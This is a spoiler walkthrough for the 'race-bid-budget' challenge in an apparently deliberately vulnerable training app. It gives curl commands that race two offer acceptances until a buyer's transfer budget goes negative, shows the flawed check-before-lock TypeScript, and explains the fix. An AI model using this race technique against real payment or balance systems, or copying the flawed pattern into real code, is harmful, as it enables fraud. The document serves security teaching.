# Deadline-day double deal (`race-bid-budget`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 4★ · **Category:** race-condition · **OWASP:** A06:2025 · **CWE:** CWE-367 (Time-of-check Time-of-use Race Condition), CWE-362

## Goal

Get your transfer budget below zero by having several offers accepted that you can't all afford.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`). You need one buyer and two sellers, so register three managers.

1. Register them and keep the tokens:

   ```bash
   B=http://127.0.0.1:3000
   reg() { curl -s $B/api/auth/register -H 'Content-Type: application/json' \
     -d "{\"username\":\"$1\",\"email\":\"$1@example.test\",\"password\":\"deadline-1\"}" | jq -r .token; }
   BUYER=$(reg deadline_buyer); S1=$(reg deadline_s1); S2=$(reg deadline_s2)
   ```

2. Give each seller a player. Any cheap one on the market will do, but they must be different players:

   ```bash
   curl -s "$B/api/transfers?status=open&page_size=100" \
     | jq -c '.items | sort_by(.asking_price)[:5][] | {listing: .id, player: .player.id, asking_price}'
   curl -s -X POST $B/api/transfers/<listing 1>/buy -H "Authorization: Bearer $S1"
   curl -s -X POST $B/api/transfers/<listing 2>/buy -H "Authorization: Bearer $S2"
   ```

3. As the buyer, offer €60M for each. An offer only has to fit in the budget on its own, so both are allowed although you have €100M:

   ```bash
   bid() { curl -s $B/api/offers -H "Authorization: Bearer $BUYER" -H 'Content-Type: application/json' \
     -d "{\"player_id\":$1,\"amount\":60000000}" | jq .id; }
   O1=$(bid <player 1>); O2=$(bid <player 2>)
   ```

   If the seller isn't the only manager with the player, add `"to_manager_id"`.

4. Accepting them one after the other fails: the second answers `409 OFFER_UNAVAILABLE`. Accept both **at the same time** instead:

   ```bash
   curl -s -X POST $B/api/offers/$O1/accept -H "Authorization: Bearer $S1" &
   curl -s -X POST $B/api/offers/$O2/accept -H "Authorization: Bearer $S2" &
   wait
   curl -s $B/api/me -H "Authorization: Bearer $BUYER" | jq .budget     # -20000000
   ```

Two background `curl`s win most of the time on an ordinary laptop. If one of them gets a `409`, that offer has expired: start again with a new buyer or cheaper bids. More sellers improve the odds, and so does sending the requests in one burst (Burp Repeater's "send group in parallel", or Turbo Intruder).

Two offers for the **same** player never work: he can only leave the squad once.

## Why it works

The vulnerable code is in `apps/api/src/routes/offers.ts`, in `POST /api/offers/:id/accept`:

```ts
// VULN(race-bid-budget)
const { rows: balance } = await client.query('SELECT budget FROM managers WHERE id = $1', [buyerId]);
const buyerBudget = balance[0].budget;
// ... row locks are taken here, and may wait for another accept to finish ...
if (buyerBudget < amount) return unavailable(client, 'INSUFFICIENT_BUDGET');
// ...
await client.query('UPDATE managers SET budget = budget - $1 WHERE id = $2 RETURNING budget', [amount, buyerId]);
```

Everything runs in a transaction and the manager rows are even locked with `FOR UPDATE`, which makes the code look safe. But the balance was read *before* the lock. With two accepts, A and B:

| A | B |
|---|---|
| reads budget: 100M | reads budget: 100M |
| locks the buyer's row | waits for the lock |
| 100M ≥ 60M, charges 60M, commits | |
| | gets the lock; its copy still says 100M |
| | 100M ≥ 60M, charges 60M → **−20M** |

A transaction does not help here: PostgreSQL's default isolation level, `READ COMMITTED`, does not notice that a value you read earlier has changed since. The lock makes the window *wider*, because the second request waits with a stale balance in its hand.

The solve fires when an accept with a positive amount leaves the buyer's budget below zero.

## How to fix it

Check the balance you are about to change, under the lock:

```ts
const { rows: managers } = await client.query(
  'SELECT id, budget FROM managers WHERE id = ANY($1::int[]) ORDER BY id FOR UPDATE',
  [[sellerId, buyerId]],
);
const buyer = managers.find((m) => m.id === buyerId);
if (buyer.budget < amount) return unavailable(client, 'INSUFFICIENT_BUDGET');
```

Or make the check part of the write, so there is no gap at all:

```sql
UPDATE managers SET budget = budget - $1 WHERE id = $2 AND budget >= $1 RETURNING budget
```

and treat "no row updated" as insufficient funds. In general:

- Keep check and use in one atomic step: a conditional `UPDATE`, or `SELECT … FOR UPDATE` before the check.
- Add a database constraint as a safety net (`CHECK (budget >= 0)`). It would have turned this bug into a harmless error.
- Compare with `POST /api/transfers/:id/buy`, which reads the budget under the lock and can't be raced.
- Test with parallel requests. Sequential tests never see this.

## References

- CWE-367: Time-of-check Time-of-use (TOCTOU) Race Condition: <https://cwe.mitre.org/data/definitions/367.html>
- OWASP Top 10:2025: <https://owasp.org/Top10/2025/>
- PortSwigger Web Security Academy — Race conditions: <https://portswigger.net/web-security/race-conditions>
- PostgreSQL documentation — Transaction isolation: <https://www.postgresql.org/docs/current/transaction-iso.html>
